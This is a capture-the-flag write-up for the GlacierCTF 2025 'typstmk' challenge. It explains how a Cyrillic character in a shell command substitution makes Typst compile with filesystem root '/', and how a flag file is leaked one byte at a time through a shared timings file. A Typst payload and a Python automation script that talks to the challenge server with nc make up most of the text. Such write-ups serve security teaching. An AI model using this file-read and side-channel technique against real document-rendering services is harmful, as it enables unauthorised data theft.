# Write-up_GlacierCTF 2025 Misc typstmk

**TL;DR:** The first `typst compile` in the challenge accidentally uses `--root /` because `$(еcho ...)` contains a Cyrillic `е` and fails, so the command substitution expands to the empty string. The compilation is run twice with the same `/tmp/0.json` timings file. In the first pass we can freely read `/flag.txt` and encode each byte as “number of pages”. The second pass (with correct `--root /tmp`) reads the populated timings JSON, decodes the byte, prints it into the PDF, and the server returns the PDF as base64 inside a tarball.

## Challenge recap

Server flow (`challenge` script):
- Reads base64 Typst source, writes `/tmp/main.typ`.
- `touch /tmp/0.json`.
- Runs `typst compile --root "$(еcho ${TMPDIR:-/tmp} 2>/dev/null)/" --timings "./{n}.json" ./main.typ`
- Deletes `/tmp/main.pdf`, then runs `typst compile --root "$(echo ${TMPDIR:-/tmp} 2>/dev/null)/" --timings "./{n}.json" ./main.typ`
- If `/tmp/main.pdf` exists, it is gzipped and base64’d back.

Because of the Cyrillic `е` in the first `--root`, the shell substitutes an empty string and Typst compiles with root `/`, letting us read `/flag.txt`. Both compilations share `/tmp/0.json`, so the second run can see timing data emitted by the first.

## Exploit plan

1. In the first compile (root `/`), check whether `0.json` is empty. If so, read `/flag.txt`, take byte `idx`, and emit `code + 1` `pagebreak()` calls. More pages ⇒ more `"page run"` entries in the timings trace.
2. In the second compile (root `/tmp`), the timings file is now populated. Parse it, count `"page run"` entries, convert back to the original byte (empirically `code = runs / 2 - 2`), and print the number in the PDF.
3. The server returns the PDF base64’d inside a tarball; parse it locally and extract the digit to rebuild the flag byte‑by‑byte.

## Typst payload

```typst
#import json
#let idx = 0
#let timings = read("0.json", encoding: none)

#if timings.len() == 0 {
  let flag = read("/flag.txt")
  let code = bytes(flag).at(idx)
  // Emit (code+1) pages to encode the byte in timings.
  for _ in range(0, code + 1) {
    pagebreak()
  }
} else {
  let events = json(timings)
  let runs = events.filter(e => e.name == "page run").len()
  // Empirical conversion from recorded runs back to the byte value.
  runs / 2 - 2
}
```

## Automation script

```python
import base64, io, re, tarfile, subprocess
from pypdf import PdfReader

template = """ ... Typst payload above with {idx} ... """

def fetch_char(idx):
    payload = base64.b64encode(template.format(idx=idx).encode()).decode() + "@\n"
    out = subprocess.run(
        ["nc", "challs.glacierctf.com", "13385"],
        input=payload.encode(), capture_output=True, timeout=30,
    ).stdout.decode()
    b64 = re.search(r"BASE64 OUTPUT START ---\n(.*?)\n\\[\\+\\] --- BASE64 OUTPUT END ---", out, re.S).group(1)
    data = base64.b64decode("".join(b64.split()))
    pdf = tarfile.open(fileobj=io.BytesIO(data), mode="r:gz").extractfile("./main.pdf").read()
    text = "".join(PdfReader(io.BytesIO(pdf)).pages[0].extract_text() or "").strip()
    return int(text)

flag = []
for i in range(64):
    val = fetch_char(i)
    flag.append(val)
    if chr(val) == "}":
        break
print("flag:", "".join(map(chr, flag)))
```

## Result

Running the script recovers the flag:

```
gctf{a87df_4nd_st1ll_f4st3r_th4n_l4t3x_28b53}
```
